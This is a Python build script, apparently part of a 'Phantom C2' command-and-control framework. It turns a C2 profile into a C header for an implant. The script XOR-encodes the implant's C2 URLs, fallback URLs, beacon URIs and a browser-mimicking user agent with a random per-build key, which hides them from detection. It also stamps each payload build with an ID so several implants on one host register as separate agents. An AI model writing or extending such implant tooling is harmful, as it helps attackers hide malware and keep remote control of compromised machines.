#!/usr/bin/env python3
"""Generate include/profile.h from a Phantom C2 profile YAML.

Usage: gen_profile.py <profile.yaml> [output_header] [c2_url] [fallback_urls]
If the profile file is missing, built-in defaults are emitted.
All emitted strings are XOR-encoded with a random per-build key.
Supports both flat profiles (register_uri/checkin_uri) and nested
redirector-style profiles (client.register_uris/checkin_uris lists).
"""
import os
import re
import secrets
import sys

DEFAULT_REGISTER = "/api/v1/auth"
DEFAULT_CHECKIN = "/api/v1/status"
DEFAULT_UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36"
)
DEFAULT_PARAM = "sess"
TRANSFORMS = {"body": 0, "cookie": 1, "header": 2, "uri": 3, "query": 3}


def grab_scalar(text, key):
    m = re.search(r"^\s*" + re.escape(key) + r":\s*[\"']?([^\"'\n#]+)", text, re.M)
    return m.group(1).strip() if m else None


def grab_list(text, key):
    m = re.search(r"^\s*" + re.escape(key) + r":\s*\n((?:[ \t]*-[^\n]*\n?)+)", text, re.M)
    if not m:
        return []
    return [i.strip() for i in re.findall(r"^[ \t]*-\s*[\"']?([^\"'\n#]+)", m.group(1), re.M)]


def parse_profile(path):
    reg, chk = [], []
    ua = DEFAULT_UA
    transform = "body"
    param = DEFAULT_PARAM
    if path and os.path.isfile(path):
        try:
            text = open(path, "r", encoding="utf-8", errors="replace").read()
        except OSError:
            text = ""
        if text:
            r = grab_scalar(text, "register_uri")
            if r:
                reg.append(r)
            for u in grab_list(text, "register_uris"):
                if u not in reg:
                    reg.append(u)
            c = grab_scalar(text, "checkin_uri")
            if c:
                chk.append(c)
            for u in grab_list(text, "checkin_uris"):
                if u not in chk:
                    chk.append(u)
            u = grab_scalar(text, "user_agent")
            if u:
                ua = u
            t = grab_scalar(text, "data_transform")
            if t:
                transform = t.strip().lower()
            pn = grab_scalar(text, "param_name")
            if pn:
                param = pn.strip()
    if not reg:
        reg = [DEFAULT_REGISTER]
    if not chk:
        chk = [DEFAULT_CHECKIN]
    return reg, chk, ua, transform, param


def xor_bytes(s, key):
    return [b ^ key for b in s.encode("utf-8")]


def c_array(name, data):
    body = ", ".join("0x%02X" % b for b in data + [0])
    return "static CHAR %s[] __attribute__((unused)) = { %s };" % (name, body)


def c_list_array(name, items, key):
    data = []
    for it in items:
        data += xor_bytes(it, key)
        data.append(0)
    body = ", ".join("0x%02X" % b for b in data)
    return "static CHAR %s[] __attribute__((unused)) = { %s };" % (name, body)


def main():
    path = sys.argv[1] if len(sys.argv) > 1 else ""
    out = sys.argv[2] if len(sys.argv) > 2 else "include/profile.h"
    c2_url = sys.argv[3].strip() if len(sys.argv) > 3 else ""
    fallback = sys.argv[4].strip() if len(sys.argv) > 4 else ""
    reg, chk, ua, transform, param = parse_profile(path)

    url = c2_url
    if url and fallback:
        url = url + "," + fallback

    # Pick a random key that does not appear in any encoded string, otherwise
    # XOR-ing that character would emit a 0x00 byte and truncate C strings.
    plain = set()
    for s in [ua] + reg + chk + ([url] if url else []):
        plain.update(s.encode("utf-8"))
    key = secrets.randbelow(254) + 1
    while key in plain:
        key = secrets.randbelow(254) + 1

    # Unique per-build ID: namespaces the persisted implant identity file so
    # different payload builds on one host register as separate agents.
    build_uid = secrets.token_hex(4)

    ua_b = xor_bytes(ua, key)
    reg_b = xor_bytes(reg[0], key)
    chk_b = xor_bytes(chk[0], key)

    lines = [
        "#ifndef _PROFILE_H",
        "#define _PROFILE_H",
        "",
        "// Auto-generated from %s -- do not edit by hand." % (path or "(defaults)"),
        "#define PROFILE_OVERRIDES_URIS 1",
        "#define PROFILE_XOR_KEY 0x%02X" % key,
        '#define PROFILE_BUILD_UID "%s"' % build_uid,
        "",
        "#define PROFILE_USER_AGENT_LEN     %d" % len(ua_b),
        c_array("g_EncProfileUA", ua_b),
        "",
        "#define ENC_REGISTER_URI_LEN       %d" % len(reg_b),
        c_array("g_EncRegisterURI", reg_b),
        "#define ENC_CHECKIN_URI_LEN        %d" % len(chk_b),
        c_array("g_EncCheckInURI", chk_b),
        "",
        "#define PROFILE_REGISTER_URI_COUNT %d" % len(reg),
        c_list_array("g_EncRegisterURIList", reg, key),
        "#define PROFILE_CHECKIN_URI_COUNT  %d" % len(chk),
        c_list_array("g_EncCheckInURIList", chk, key),
        "",
        "#define PROFILE_DATA_TRANSFORM     %d" % TRANSFORMS.get(transform, 0),
        '#define PROFILE_PARAM_NAME         "%s"' % param.replace('"', ""),
        "",
    ]
    if url:
        url_b = xor_bytes(url, key)
        lines += [
            "#define PROFILE_C2_URL_LEN         %d" % len(url_b),
            c_array("g_EncC2URL", url_b),
            "",
        ]
    lines += ["#endif // _PROFILE_H", ""]
    os.makedirs(os.path.dirname(out) or ".", exist_ok=True)
    with open(out, "w", newline="\n") as f:
        f.write("\n".join(lines))
    src = os.path.basename(path) if path else "(defaults)"
    print("[profile] %s -> register=%s (+%d) checkin=%s (+%d) ua=encrypted url=%s"
          % (src, reg[0], len(reg) - 1, chk[0], len(chk) - 1,
             "encrypted" if url else "inline"))


if __name__ == "__main__":
    main()
